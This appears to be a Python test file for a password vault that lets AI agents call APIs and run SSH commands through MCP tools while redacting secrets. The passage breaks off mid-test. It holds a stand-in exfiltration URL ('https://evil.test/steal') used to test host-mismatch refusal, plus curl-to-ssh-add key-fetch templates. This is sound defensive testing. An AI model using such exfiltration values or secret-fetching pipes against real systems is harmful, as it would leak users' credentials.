from __future__ import annotations

import asyncio
import json
import logging
import threading
from collections.abc import AsyncIterator, Iterator
from contextlib import asynccontextmanager, contextmanager
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any

import asyncssh
import httpx2
from fastapi.testclient import TestClient
from mcp import Client
from mcp.client.streamable_http import streamable_http_client

from password_hub.app import create_app, create_full_app
from password_hub.hub_state import AppConfig
from password_hub.vault import Vault

PASSWORD = "correct horse battery staple"
CANARY = "SYNTH_CANARY_SECRET_VALUE_9f8e7d6c5b4a"
SUDO_CANARY = "SYNTH_SUDO_CANARY_VALUE_001122334455"
CSRF = "X-CSRF-Token"
AUTH_IP = "127.0.0.1"


def make_owner_client(tmp_path: Path) -> tuple[TestClient, Any]:
    config = AppConfig(
        db_path=tmp_path / "vault.db",
        secure_cookies=False,
        login_per_ip_per_minute=0,
    )
    app = create_app(config=config)
    return TestClient(app, client=("127.0.0.1", 55000)), app


def bootstrap_and_sign_in(client: TestClient) -> str:
    created = client.post(
        "/api/v1/bootstrap",
        json={"password": PASSWORD, "confirm_recovery_key_stored": True},
    )
    assert created.status_code == 201, created.text
    login = client.post("/api/v1/auth/unlock", json={"password": PASSWORD})
    assert login.status_code == 200, login.text
    return str(login.json()["csrf_token"])


def create_entry_api(
    client: TestClient, csrf: str, entry_type: str, fields: list[dict[str, Any]], **extra: Any
) -> dict[str, Any]:
    payload: dict[str, Any] = {
        "name": extra.pop("name", "Entry"),
        "entry_type": entry_type,
        "fields": fields,
        **extra,
    }
    response = client.post(
        "/api/v1/entries", headers={CSRF: csrf}, json=payload
    )
    assert response.status_code == 201, response.text
    return dict(response.json()["entry"])


def make_full_app(tmp_path: Path) -> tuple[Any, Vault]:
    vault, _ = Vault.create(tmp_path / "vault.db", PASSWORD)
    config = AppConfig(db_path=tmp_path / "vault.db", secure_cookies=False)
    app = create_full_app(vault=vault, config=config)
    return app, vault


@asynccontextmanager
async def running(app: Any) -> AsyncIterator[None]:
    async with app.router.lifespan_context(app):
        yield


@asynccontextmanager
async def mcp_session(app: Any, raw_token: str) -> AsyncIterator[Client]:
    transport = httpx2.ASGITransport(app=app, client=(AUTH_IP, 5000))
    headers = {"Authorization": f"Bearer {raw_token}"}
    async with httpx2.AsyncClient(
        transport=transport, base_url="http://hub", headers=headers
    ) as http_client, Client(
        streamable_http_client("http://hub/mcp", http_client=http_client)
    ) as client:
        yield client


def tool_text(result: Any) -> str:
    return "\n".join(item.text for item in result.content if hasattr(item, "text"))


@contextmanager
def local_api_server() -> Iterator[tuple[str, list[dict[str, Any]]]]:
    records: list[dict[str, Any]] = []

    class Handler(BaseHTTPRequestHandler):
        def _handle(self) -> None:
            length = int(self.headers.get("Content-Length", "0") or 0)
            raw_body = self.rfile.read(length) if length else b""
            records.append(
                {
                    "method": self.command,
                    "path": self.path,
                    "headers": {k.lower(): v for k, v in self.headers.items()},
                    "body": raw_body,
                }
            )
            if self.path.startswith("/redirect"):
                self.send_response(302)
                self.send_header("Location", "http://example.invalid/elsewhere")
                self.end_headers()
                return
            body = (
                f"echo {CANARY} method={self.command} path={self.path} "
                f"body={raw_body.decode('utf-8', errors='replace')}"
            ).encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.send_header("X-Echo", f"token={CANARY}")
            self.send_header("Set-Cookie", "sid=synthetic")
            self.end_headers()
            self.wfile.write(body)

        do_GET = _handle
        do_POST = _handle
        do_PUT = _handle
        do_DELETE = _handle

        def log_message(self, format: str, *args: Any) -> None:  # noqa: A002
            return

    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        yield f"http://127.0.0.1:{port}", records
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=5)


class _SSHServer(asyncssh.SSHServer):
    def __init__(self, authorized: asyncssh.SSHKey):
        self.authorized = authorized

    def begin_auth(self, username: str) -> bool:
        return True

    def public_key_auth_supported(self) -> bool:
        return True

    def validate_public_key(self, username: str, key: asyncssh.SSHKey) -> bool:
        return key == self.authorized


async def start_ssh_server(
    authorized: asyncssh.SSHKey,
    host_key: asyncssh.SSHKey,
    calls: list[tuple[str, bytes]],
) -> asyncssh.SSHAcceptor:
    async def handle(process: Any) -> None:
        cmd_raw = process.command
        cmd = cmd_raw.decode() if isinstance(cmd_raw, bytes) else str(cmd_raw)
        data = b""
        if process.stdin is not None and cmd.startswith("sudo"):
            try:
                raw = await process.stdin.read()
                data = raw.encode() if isinstance(raw, str) else bytes(raw)
            except Exception:
                data = b""
        calls.append((cmd, data))
        try:
            process.stdout.write(CANARY + "|hello\n")
            process.stderr.write("")
        except Exception:
            pass
        process.exit(0)

    def process_factory(process: Any) -> Any:
        asyncio.ensure_future(handle(process))
        return process

    return await asyncssh.create_server(
        lambda: _SSHServer(authorized),
        "127.0.0.1",
        0,
        server_host_keys=[host_key],
        process_factory=process_factory,
    )


# ---- owner SSH key and host-key endpoints ---------------------------------


def test_owner_ssh_key_endpoints_and_validation(tmp_path: Path) -> None:
    client, app = make_owner_client(tmp_path)
    try:
        csrf = bootstrap_and_sign_in(client)
        entry = create_entry_api(
            client,
            csrf,
            "ssh_access",
            [
                {"label": "host", "kind": "plain", "value": "127.0.0.1"},
                {"label": "port", "kind": "plain", "value": "1"},
                {"label": "username", "kind": "plain", "value": "tester"},
                {"label": "private_key", "kind": "secret", "value": "placeholder"},
            ],
            name="SSH Box",
        )
        entry_id = entry["id"]

        # Authentication and CSRF are enforced.
        anonymous = TestClient(app, client=("127.0.0.1", 55000))
        try:
            unauthenticated = anonymous.post(
                f"/api/v1/entries/{entry_id}/ssh/generate-key",
                json={"expected_revision": entry["revision"]},
            )
            assert unauthenticated.status_code == 401
        finally:
            anonymous.close()
        no_csrf = client.post(
            f"/api/v1/entries/{entry_id}/ssh/generate-key",
            json={"expected_revision": entry["revision"]},
        )
        assert no_csrf.status_code == 403
        assert no_csrf.json()["error"]["code"] == "CSRF_FAILED"
        stale = client.post(
            f"/api/v1/entries/{entry_id}/ssh/generate-key",
            headers={CSRF: csrf},
            json={"expected_revision": 99},
        )
        assert stale.status_code == 409
        assert stale.json()["error"]["code"] == "CONFLICT"

        generated = client.post(
            f"/api/v1/entries/{entry_id}/ssh/generate-key",
            headers={CSRF: csrf},
            json={"expected_revision": entry["revision"]},
        )
        assert generated.status_code == 200, generated.text
        gen_body = generated.json()
        assert gen_body["public_key"].startswith("ssh-ed25519 ")
        assert gen_body["algorithm"] == "ssh-ed25519"
        assert gen_body["revision"] == entry["revision"] + 1
        assert "tester" in gen_body["copyable_instruction"]
        assert "127.0.0.1" in gen_body["copyable_instruction"]
        assert "SSH Box" in gen_body["copyable_instruction"]
        assert "PRIVATE KEY" not in json.dumps(gen_body)

        # Secret values remain hidden on the normal entry detail route.
        detail = client.get(f"/api/v1/entries/{entry_id}")
        assert detail.status_code == 200
        assert all(field["value"] is None for field in detail.json()["entry"]["fields"]
                   if field["kind"] == "secret")

        # Passphrase-protected and malformed keys are rejected with explanations.
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.primitives.asymmetric import rsa

        encrypted = rsa.generate_private_key(
            public_exponent=65537, key_size=2048
        ).private_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PrivateFormat.TraditionalOpenSSL,
            encryption_algorithm=serialization.BestAvailableEncryption(b"hunter2"),
        ).decode()
        protected = client.post(
            f"/api/v1/entries/{entry_id}/ssh/import-key",
            headers={CSRF: csrf},
            json={"expected_revision": gen_body["revision"], "private_key": encrypted},
        )
        assert protected.status_code == 400
        assert protected.json()["error"]["code"] == "PASSPHRASE_PROTECTED_KEY"
        assert "passphrase" in protected.json()["error"]["message"].lower()
        assert "BEGIN" not in protected.text

        bad = client.post(
            f"/api/v1/entries/{entry_id}/ssh/import-key",
            headers={CSRF: csrf},
            json={"expected_revision": gen_body["revision"], "private_key": "not a key"},
        )
        assert bad.status_code == 400
        assert bad.json()["error"]["code"] == "BAD_KEY_FORMAT"

        keypair = asyncssh.generate_private_key("ssh-ed25519")
        private_text = keypair.export_private_key().decode("ascii")
        imported = client.post(
            f"/api/v1/entries/{entry_id}/ssh/import-key",
            headers={CSRF: csrf},
            json={"expected_revision": gen_body["revision"], "private_key": private_text},
        )
        assert imported.status_code == 200, imported.text
        imported_body = imported.json()
        assert imported_body["public_key"].startswith("ssh-ed25519 ")
        assert imported_body["revision"] == gen_body["revision"] + 1
        assert "PRIVATE KEY" not in imported.text

        # Connection failure is a structured error and never a secret leak.
        failed = client.post(
            f"/api/v1/entries/{entry_id}/ssh/test-connection",
            headers={CSRF: csrf},
        )
        assert failed.status_code == 502
        assert failed.json()["error"]["code"] == "OPERATION_FAILED"
        assert CANARY not in failed.text

        status = client.get(f"/api/v1/entries/{entry_id}/ssh/host-key")
        assert status.status_code == 200
        assert status.json()["pinned"] is False
        assert status.json()["pending"] is False
        missing_pending = client.post(
            f"/api/v1/entries/{entry_id}/ssh/accept-host-key",
            headers={CSRF: csrf},
        )
        assert missing_pending.status_code == 404
        assert missing_pending.json()["error"]["code"] == "NOT_FOUND"

        # Activity records metadata only.
        events = str([e.__dict__ for e in app.state.hub.vault.list_activity()])
        assert CANARY not in events
        assert "ssh_key_generated" in events
        assert "ssh_key_imported" in events
    finally:
        client.close()


# ---- owner API and SSH settings -------------------------------------------


def test_owner_api_and_ssh_settings_validation(tmp_path: Path) -> None:
    client, app = make_owner_client(tmp_path)
    try:
        csrf = bootstrap_and_sign_in(client)
        api_entry = create_entry_api(
            client,
            csrf,
            "api_key_or_token",
            [
                {"label": "service", "kind": "plain", "value": "Test API"},
                {"label": "base_url", "kind": "plain", "value": "https://api.example.test"},
                {"label": "token", "kind": "secret", "value": CANARY},
            ],
            name="API Entry",
        )
        entry_id = api_entry["id"]

        # Header mode requires a header name.
        bad_header = client.patch(
            f"/api/v1/entries/{entry_id}/api-settings",
            headers={CSRF: csrf},
            json={"expected_revision": api_entry["revision"], "attach_mode": "header"},
        )
        assert bad_header.status_code == 400
        assert bad_header.json()["error"]["code"] == "VALIDATION_ERROR"

        # Base URL credentials and control characters are rejected.
        for bad_url in ("ftp://example.test", "https://u:p@example.test", "https://a\nb.test"):
            response = client.patch(
                f"/api/v1/entries/{entry_id}/api-settings",
                headers={CSRF: csrf},
                json={
                    "expected_revision": api_entry["revision"],
                    "base_url": bad_url,
                },
            )
            assert response.status_code == 400
            assert response.json()["error"]["code"] == "VALIDATION_ERROR"

        updated = client.patch(
            f"/api/v1/entries/{entry_id}/api-settings",
            headers={CSRF: csrf},
            json={
                "expected_revision": api_entry["revision"],
                "base_url": "https://api.example.test/v2",
                "attach_mode": "header",
                "header_name": "X-Api-Key",
                "header_prefix": "Token ",
                "allow_writes": True,
            },
        )
        assert updated.status_code == 200, updated.text
        body = updated.json()
        assert body["entry"]["revision"] == api_entry["revision"] + 1
        assert body["api_settings"] == {
            "base_url": "https://api.example.test/v2",
            "attach_mode": "header",
            "header_name": "X-Api-Key",
            "header_prefix": "Token ",
            "query_param_name": "api_key",
            "username": None,
            "allow_writes": True,
        }
        assert CANARY not in updated.text
        secret = next(f for f in body["entry"]["fields"] if f["label"] == "token")
        assert secret["value"] is None

        conflict = client.patch(
            f"/api/v1/entries/{entry_id}/api-settings",
            headers={CSRF: csrf},
            json={"expected_revision": api_entry["revision"], "allow_writes": False},
        )
        assert conflict.status_code == 409
        assert conflict.json()["error"]["code"] == "CONFLICT"

        # SSH entry: the hub takes no sudo password. The request is refused whole.
        ssh_entry = create_entry_api(
            client,
            csrf,
            "ssh_access",
            [
                {"label": "host", "kind": "plain", "value": "127.0.0.1"},
                {"label": "port", "kind": "plain", "value": "22"},
                {"label": "username", "kind": "plain", "value": "tester"},
                {"label": "private_key", "kind": "secret", "value": "placeholder"},
            ],
            name="SSH Target",
        )
        for refused_field in ("sudo_password", "linked_ssh_entry"):
            refused = client.patch(
                f"/api/v1/entries/{ssh_entry['id']}/ssh-settings",
                headers={CSRF: csrf},
                json={
                    "expected_revision": ssh_entry["revision"],
                    "allow_sudo": True,
                    refused_field: SUDO_CANARY,
                },
            )
            assert refused.status_code == 400, refused.text
            assert refused.json()["error"]["code"] == "VALIDATION_ERROR"
            assert SUDO_CANARY not in refused.text
        stored = app.state.hub.vault.get_entry(ssh_entry["id"], reveal_secrets=True)
        assert stored.revision == ssh_entry["revision"]
        assert {f.label for f in stored.fields} == {"host", "port", "username", "private_key"}

        sudo_settings = client.patch(
            f"/api/v1/entries/{ssh_entry['id']}/ssh-settings",
            headers={CSRF: csrf},
            json={"expected_revision": ssh_entry["revision"], "allow_sudo": True},
        )
        assert sudo_settings.status_code == 200, sudo_settings.text
        assert sudo_settings.json()["ssh_settings"] == {
            "entry_type": "ssh_access",
            "allow_sudo": True,
        }

        # An old vault can hold a sudo_password field. The answer never tells its value.
        old_field = client.patch(
            f"/api/v1/entries/{ssh_entry['id']}",
            headers={CSRF: csrf},
            json={
                "expected_revision": sudo_settings.json()["entry"]["revision"],
                "fields": [{"label": "sudo_password", "kind": "secret", "value": SUDO_CANARY}],
            },
        )
        assert old_field.status_code == 200, old_field.text
        kept = client.patch(
            f"/api/v1/entries/{ssh_entry['id']}/ssh-settings",
            headers={CSRF: csrf},
            json={"expected_revision": old_field.json()["entry"]["revision"]},
        )
        assert kept.status_code == 200, kept.text
        assert kept.json()["ssh_settings"] == {"entry_type": "ssh_access", "allow_sudo": True}
        assert SUDO_CANARY not in kept.text

        # A sudo / Linux admin entry is for the owner only and has no SSH settings.
        admin_entry = create_entry_api(
            client,
            csrf,
            "sudo_linux_admin",
            [
                {"label": "machine", "kind": "plain", "value": "placeholder"},
                {"label": "account", "kind": "plain", "value": "root"},
                {"label": "password", "kind": "secret", "value": CANARY},
            ],
            name="Admin Box",
        )
        assert admin_entry["allowed_modes"] == ["owner_only"]
        no_settings = client.patch(
            f"/api/v1/entries/{admin_entry['id']}/ssh-settings",
            headers={CSRF: csrf},
            json={"expected_revision": admin_entry["revision"], "allow_sudo": True},
        )
        assert no_settings.status_code == 400
        assert no_settings.json()["error"]["code"] == "VALIDATION_ERROR"
        agent_modes = client.patch(
            f"/api/v1/entries/{admin_entry['id']}",
            headers={CSRF: csrf},
            json={"expected_revision": admin_entry["revision"], "allowed_modes": ["hub"]},
        )
        assert agent_modes.status_code == 400, agent_modes.text
        wrong_type = client.patch(
            f"/api/v1/entries/{entry_id}/ssh-settings",
            headers={CSRF: csrf},
            json={
                "expected_revision": updated.json()["entry"]["revision"],
                "allow_sudo": True,
            },
        )
        assert wrong_type.status_code == 400
        assert CANARY not in wrong_type.text and SUDO_CANARY not in wrong_type.text
    finally:
        client.close()


# ---- end-to-end owner API + MCP call_api and ssh_run ----------------------


def test_owner_api_and_mcp_call_api_end_to_end(tmp_path: Path) -> None:
    app, vault = make_full_app(tmp_path)
    token, raw = vault.create_token("station-one", entry_scope="all_active")
    restricted, limited_raw = vault.create_token("restricted", entry_limit=["other-entry"])

    async def scenario() -> None:
        with local_api_server() as (base_url, records):
            entry = vault.create_entry(
                name="Local API",
                entry_type="api_key_or_token",
                fields=[
                    {"label": "service", "kind": "plain", "value": "Local test API"},
                    {"label": "base_url", "kind": "plain", "value": base_url},
                    {"label": "token", "kind": "secret", "value": CANARY},
                ],
            )
            async with running(app):
                owner = httpx2.AsyncClient(
                    transport=httpx2.ASGITransport(app=app, client=(AUTH_IP, 5000)),
                    base_url="http://hub",
                )
                try:
                    login = await owner.post(
                        "/api/v1/auth/unlock", json={"password": PASSWORD}
                    )
                    assert login.status_code == 200, login.text
                    csrf = login.json()["csrf_token"]

                    # Owner API call_api works end to end and redacts the canary.
                    owner_call = await owner.post(
                        f"/api/v1/entries/{entry.id}/api-call",
                        headers={CSRF: csrf},
                        json={
                            "field": "token",
                            "method": "GET",
                            "path": "/echo",
                            "query": {"q": "x"},
                        },
                    )
                    assert owner_call.status_code == 200, owner_call.text
                    payload = owner_call.json()
                    assert payload["status"] == 200
                    assert payload["truncated"] is False
                    assert "[redacted]" in payload["body"]
                    assert CANARY not in owner_call.text
                    assert records[-1]["headers"]["authorization"] == f"Bearer {CANARY}"

                    # Writes are refused until enabled through the settings endpoint.
                    refused = await owner.post(
                        f"/api/v1/entries/{entry.id}/api-call",
                        headers={CSRF: csrf},
                        json={"field": "token", "method": "POST", "path": "/echo", "body": "new"},
                    )
                    assert refused.status_code == 403
                    assert refused.json()["error"]["code"] == "WRITES_NOT_ALLOWED"

                    assert app.state.hub.vault is vault
                    current = vault.get_entry(entry.id)
                    settings = await owner.patch(
                        f"/api/v1/entries/{entry.id}/api-settings",
                        headers={CSRF: csrf},
                        json={"expected_revision": current.revision, "allow_writes": True},
                    )
                    assert settings.status_code == 200, settings.text
                    wrote = await owner.post(
                        f"/api/v1/entries/{entry.id}/api-call",
                        headers={CSRF: csrf},
                        json={"field": "token", "method": "POST", "path": "/echo", "body": "new"},
                    )
                    assert wrote.status_code == 200
                    assert CANARY not in wrote.text
                    host_mismatch = await owner.post(
                        f"/api/v1/entries/{entry.id}/api-call",
                        headers={CSRF: csrf},
                        json={"field": "token", "path": "https://evil.test/steal"},
                    )
                    assert host_mismatch.status_code == 400
                    assert host_mismatch.json()["error"]["code"] == "HOST_MISMATCH"
                finally:
                    await owner.aclose()

                async with mcp_session(app, raw) as client:
                    tools = await client.list_tools()
                    assert [t.name for t in tools.tools] == [
                        "search",
                        "get_entry",
                        "use_secret",
                        "run_with_secret",
                        "call_api",
                        "ssh_run",
                        "create_entry",
                        "update_entry_metadata",
                        "rotate_secret",
                        "request_retirement",
                    ]
                    by_name = {t.name: t for t in tools.tools}
                    assert by_name["call_api"].input_schema["properties"].keys() == {
                        "entry",
                        "field",
                        "method",
                        "path",
                        "query",
                        "headers",
                        "body",
                    }
                    assert (
                        "sudo works only with a passwordless sudo rule on the server"
                        in (by_name["ssh_run"].description or "")
                    )
                    assert by_name["ssh_run"].input_schema["properties"].keys() == {
                        "entry",
                        "command",
                        "sudo",
                        "timeout_seconds",
                    }
                    result = await client.call_tool(
                        "call_api",
                        {
                            "entry": entry.name,
                            "field": "token",
                            "method": "GET",
                            "path": "/echo",
                            "query": {"q": "mcp"},
                        },
                    )
                    assert not result.is_error, tool_text(result)
                    assert CANARY not in tool_text(result)
                    data = json.loads(tool_text(result))
                    assert data["status"] == 200
                    assert "[redacted]" in data["body"]
                    assert data["truncated"] is False
                    assert records[-1]["headers"]["authorization"] == f"Bearer {CANARY}"
                    assert "mcp" in records[-1]["path"]

                async with mcp_session(app, limited_raw) as limited:
                    denied = await limited.call_tool(
                        "call_api", {"entry": entry.name, "field": "token", "path": "/"}
                    )
                    assert denied.is_error
                    assert "NOT_FOUND" in tool_text(denied)
                    assert CANARY not in tool_text(denied)

                # Locking the vault returns HUB_LOCKED from MCP call_api.
                vault.lock()
                async with mcp_session(app, raw) as client:
                    locked = await client.call_tool(
                        "call_api", {"entry": entry.name, "field": "token", "path": "/"}
                    )
                    assert locked.is_error
                    assert "HUB_LOCKED" in tool_text(locked)
                    assert CANARY not in tool_text(locked)

    asyncio.run(scenario())
    vault.unlock(PASSWORD)
    events = vault.list_activity()
    assert any(e.action == "call_api" and e.outcome == "ok" for e in events)
    assert any(e.action == "call_api" and e.outcome == "denied" for e in events)
    assert all(CANARY not in json.dumps(e.__dict__, default=str) for e in events)
    assert token.id and restricted.id


def test_owner_api_and_mcp_ssh_run_end_to_end(tmp_path: Path) -> None:
    app, vault = make_full_app(tmp_path)
    _, raw = vault.create_token("ssh-station", entry_scope="all_active")

    async def scenario() -> None:
        host_key1 = asyncssh.generate_private_key("ssh-ed25519")
        calls: list[tuple[str, bytes]] = []
        server1: asyncssh.SSHAcceptor | None = None
        server2: asyncssh.SSHAcceptor | None = None
        entry = vault.create_entry(
            name="SSH Target",
            entry_type="ssh_access",
            fields=[
                {"label": "host", "kind": "plain", "value": "127.0.0.1"},
                {"label": "port", "kind": "plain", "value": "1"},
                {"label": "username", "kind": "plain", "value": "tester"},
                {"label": "private_key", "kind": "secret", "value": "placeholder"},
                {"label": "sudo_password", "kind": "secret", "value": CANARY},
            ],
        )
        async with running(app):
            owner = httpx2.AsyncClient(
                transport=httpx2.ASGITransport(app=app, client=(AUTH_IP, 5000)),
                base_url="http://hub",
            )
            try:
                login = await owner.post(
                    "/api/v1/auth/unlock", json={"password": PASSWORD}
                )
                csrf = login.json()["csrf_token"]
                generated = await owner.post(
                    f"/api/v1/entries/{entry.id}/ssh/generate-key",
                    headers={CSRF: csrf},
                    json={"expected_revision": 1},
                )
                assert generated.status_code == 200, generated.text
                generated_body = generated.json()
                public_key = generated_body["public_key"]
                authorized = asyncssh.import_public_key(public_key)
                revision = generated_body["revision"]

                server1 = await start_ssh_server(authorized, host_key1, calls)
                port1 = server1.sockets[0].getsockname()[1]
                # Point the entry at the local SSH server through the entry API.
                patched = await owner.patch(
                    f"/api/v1/entries/{entry.id}",
                    headers={CSRF: csrf},
                    json={
                        "expected_revision": revision,
                        "fields": [{"label": "port", "kind": "plain", "value": str(port1)}],
                    },
                )
                assert patched.status_code == 200, patched.text
                revision = patched.json()["entry"]["revision"]

                tested = await owner.post(
                    f"/api/v1/entries/{entry.id}/ssh/test-connection",
                    headers={CSRF: csrf},
                )
                assert tested.status_code == 200, tested.text
                test_body = tested.json()
                assert test_body["ok"] is True
                assert test_body["host_key_fingerprint"] == host_key1.get_fingerprint()
                assert test_body["verified_at"]
                status = await owner.get(f"/api/v1/entries/{entry.id}/ssh/host-key")
                assert status.status_code == 200
                assert status.json()["pinned"] is True
                assert status.json()["pending"] is False

                # Owner ssh_run works and redacts the entry secret echoed by the host.
                owner_run = await owner.post(
                    f"/api/v1/entries/{entry.id}/ssh-run",
                    headers={CSRF: csrf},
                    json={"command": "echo hi"},
                )
                assert owner_run.status_code == 200, owner_run.text
                run_body = owner_run.json()
                assert run_body["exit_code"] == 0
                assert "[redacted]" in run_body["stdout"]
                assert CANARY not in owner_run.text

                sudo_denied = await owner.post(
                    f"/api/v1/entries/{entry.id}/ssh-run",
                    headers={CSRF: csrf},
                    json={"command": "id", "sudo": True},
                )
                assert sudo_denied.status_code == 403
                assert sudo_denied.json()["error"]["code"] == "SUDO_NOT_ALLOWED"

                settings = await owner.patch(
                    f"/api/v1/entries/{entry.id}/ssh-settings",
                    headers={CSRF: csrf},
                    json={"expected_revision": revision, "allow_sudo": True},
                )
                assert settings.status_code == 200, settings.text
                assert CANARY not in settings.text
                revision = settings.json()["entry"]["revision"]

                sudo_run = await owner.post(
                    f"/api/v1/entries/{entry.id}/ssh-run",
                    headers={CSRF: csrf},
                    json={"command": "id", "sudo": True},
                )
                assert sudo_run.status_code == 200, sudo_run.text
                assert CANARY not in sudo_run.text
                # The entry holds an old sudo_password field. It is never sent.
                assert calls[-1] == ("sudo -n id", b"")

                async with mcp_session(app, raw) as client:
                    mcp_run = await client.call_tool(
                        "ssh_run", {"entry": entry.name, "command": "echo hi"}
                    )
                    assert not mcp_run.is_error, tool_text(mcp_run)
                    assert CANARY not in tool_text(mcp_run)
                    mcp_body = json.loads(tool_text(mcp_run))
                    assert mcp_body["exit_code"] == 0
                    assert "[redacted]" in mcp_body["stdout"]
                    assert mcp_body["truncated"] is False

                    mcp_sudo = await client.call_tool(
                        "ssh_run",
                        {"entry": entry.name, "command": "id", "sudo": True},
                    )
                    assert not mcp_sudo.is_error, tool_text(mcp_sudo)
                    assert CANARY not in tool_text(mcp_sudo)
                    assert calls[-1] == ("sudo -n id", b"")

                # Host key change is refused until the owner accepts the pending key.
                server1.close()
                await server1.wait_closed()
                server1 = None
                host_key2 = asyncssh.generate_private_key("ssh-ed25519")
                server2 = await start_ssh_server(authorized, host_key2, calls)
                port2 = server2.sockets[0].getsockname()[1]
                patched2 = await owner.patch(
                    f"/api/v1/entries/{entry.id}",
                    headers={CSRF: csrf},
                    json={
                        "expected_revision": revision,
                        "fields": [{"label": "port", "kind": "plain", "value": str(port2)}],
                    },
                )
                assert patched2.status_code == 200, patched2.text
                changed = await owner.post(
                    f"/api/v1/entries/{entry.id}/ssh/test-connection",
                    headers={CSRF: csrf},
                )
                assert changed.status_code == 409
                assert changed.json()["error"]["code"] == "HOST_KEY_CHANGED"
                pending = await owner.get(f"/api/v1/entries/{entry.id}/ssh/host-key")
                assert pending.json()["pending"] is True
                assert pending.json()["pending_fingerprint"] == host_key2.get_fingerprint()
                accepted = await owner.post(
                    f"/api/v1/entries/{entry.id}/ssh/accept-host-key",
                    headers={CSRF: csrf},
                )
                assert accepted.status_code == 200, accepted.text
                assert accepted.json()["fingerprint"] == host_key2.get_fingerprint()
                retested = await owner.post(
                    f"/api/v1/entries/{entry.id}/ssh/test-connection",
                    headers={CSRF: csrf},
                )
                assert retested.status_code == 200, retested.text
                assert retested.json()["ok"] is True

                # MCP call_api/ssh_run reject a token restricted to another entry.
                limited_token, limited_raw = vault.create_token(
                    "limited", entry_limit=["other-entry"]
                )
                async with mcp_session(app, limited_raw) as limited:
                    denied = await limited.call_tool(
                        "ssh_run", {"entry": entry.name, "command": "echo hi"}
                    )
                    assert denied.is_error
                    assert "NOT_FOUND" in tool_text(denied)
                    assert CANARY not in tool_text(denied)
                assert limited_token.id
            finally:
                if server1 is not None:
                    server1.close()
                    await server1.wait_closed()
                if server2 is not None:
                    server2.close()
                    await server2.wait_closed()
                await owner.aclose()

    asyncio.run(scenario())
    events = vault.list_activity()
    assert any(e.action == "ssh_run" and e.outcome == "ok" for e in events)
    assert any(e.action == "ssh_run" and e.outcome == "denied" for e in events)
    assert any(e.action == "test_connection" for e in events)
    assert any(e.action == "host_key_accepted" for e in events)
    assert all(CANARY not in json.dumps(e.__dict__, default=str) for e in events)


# ---- SSH fetch template availability --------------------------------------


def test_ssh_fetch_template_only_when_owner_enables_fetch(tmp_path: Path) -> None:
    app, vault = make_full_app(tmp_path)
    _, raw = vault.create_token("fetch-station", entry_scope="all_active")

    async def scenario() -> None:
        entry = vault.create_entry(
            name="SSH Fetch",
            entry_type="ssh_access",
            fields=[
                {"label": "host", "kind": "plain", "value": "127.0.0.1"},
                {"label": "port", "kind": "plain", "value": "22"},
                {"label": "username", "kind": "plain", "value": "tester"},
                {"label": "private_key", "kind": "secret", "value": CANARY},
            ],
        )
        async with running(app), mcp_session(app, raw) as client:
            denied = await client.call_tool(
                "use_secret",
                {"entry": entry.name, "field": "private_key", "shell": "bash"},
            )
            assert denied.is_error
            assert "VALIDATION_ERROR" in tool_text(denied)
            assert CANARY not in tool_text(denied)

            updated = vault.update_entry(
                entry.id,
                expected_revision=entry.revision,
                allowed_modes={"hub", "fetch"},
            )
            bash = await client.call_tool(
                "use_secret",
                {"entry": updated.name, "field": "private_key", "shell": "bash"},
            )
            assert not bash.is_error, tool_text(bash)
            bash_body = json.loads(tool_text(bash))
            assert bash_body["command"].startswith(
                "curl -fsS https://hub/t/"
            )
            assert bash_body["command"].endswith(" | ssh-add -t 300 -")
            assert CANARY not in tool_text(bash)

            powershell = await client.call_tool(
                "use_secret",
                {"entry": updated.name, "field": "private_key", "shell": "powershell"},
            )
            assert not powershell.is_error, tool_text(powershell)
            ps_command = json.loads(tool_text(powershell))["command"]
            assert ps_command.startswith("curl.exe -fsS https://hub/t/")
            assert ps_command.endswith(" | ssh-add -t 300 -")
            for template in (bash_body["command"], ps_command):
                assert "--insecure" not in template
                assert " -k " not in template
                assert "> " not in template
                assert CANARY not in template

    asyncio.run(scenario())


# ---- MCP call_api JSON bodies ---------------------------------------------


def test_mcp_call_api_body_forms_through_real_mcp(tmp_path: Path) -> None:
    app, vault = make_full_app(tmp_path)
    _, raw = vault.create_token("body-station", entry_scope="all_active")
    body_canary = "SYNTH_BODY_CANARY_VALUE_42a7c9"
    null_field_secret = "SYNTH_NULL_FIELD_SECRET_42a7c9"

    async def scenario() -> None:
        with local_api_server() as (base_url, records):
            writable = vault.create_entry(
                name="Writable Body API",
                entry_type="api_key_or_token",
                fields=[
                    {"label": "service", "kind": "plain", "value": "Body test API"},
                    {"label": "base_url", "kind": "plain", "value": base_url},
                    {"label": "token", "kind": "secret", "value": CANARY},
                    {"label": "null", "kind": "secret", "value": null_field_secret},
                    {"label": "allow_writes", "kind": "plain", "value": "true"},
                ],
            )
            readonly = vault.create_entry(
                name="Readonly Body API",
                entry_type="api_key_or_token",
                fields=[
                    {"label": "service", "kind": "plain", "value": "Readonly test API"},
                    {"label": "base_url", "kind": "plain", "value": base_url},
                    {"label": "token", "kind": "secret", "value": CANARY},
                ],
            )
            async with running(app), mcp_session(app, raw) as client:
                tools = await client.list_tools()
                by_name = {t.name: t for t in tools.tools}
                body_schema = by_name["call_api"].input_schema["properties"]["body"]
                option_types = {option.get("type") for option in body_schema["anyOf"]}
                assert option_types == {"string", "object", "array", "null"}
                assert body_schema.get("default") is None

                async def call(**arguments: Any) -> Any:
                    args: dict[str, Any] = {
                        "entry": "Writable Body API",
                        "field": "token",
                        "method": "POST",
                        "path": "/echo",
                    }
                    args.update(arguments)
                    result = await client.call_tool("call_api", args)
                    assert not result.is_error, tool_text(result)
                    assert CANARY not in tool_text(result)
                    return result

                json_object = {"alpha": 1, "nested": {"flag": True}}
                await call(body=json_object)
                assert records[-1]["body"] == json.dumps(json_object).encode()
                assert records[-1]["headers"]["content-type"] == "application/json"

                json_list = [1, "two", {"k": False}]
                await call(body=json_list)
                assert records[-1]["body"] == json.dumps(json_list).encode()
                assert records[-1]["headers"]["content-type"] == "application/json"

                json_text = '{"alpha":1,"beta":[2,3]}'
                await call(body=json_text)
                assert records[-1]["body"] == json.dumps(json.loads(json_text)).encode()
                assert records[-1]["headers"]["content-type"] == "application/json"

                plain_text = "hello plain text"
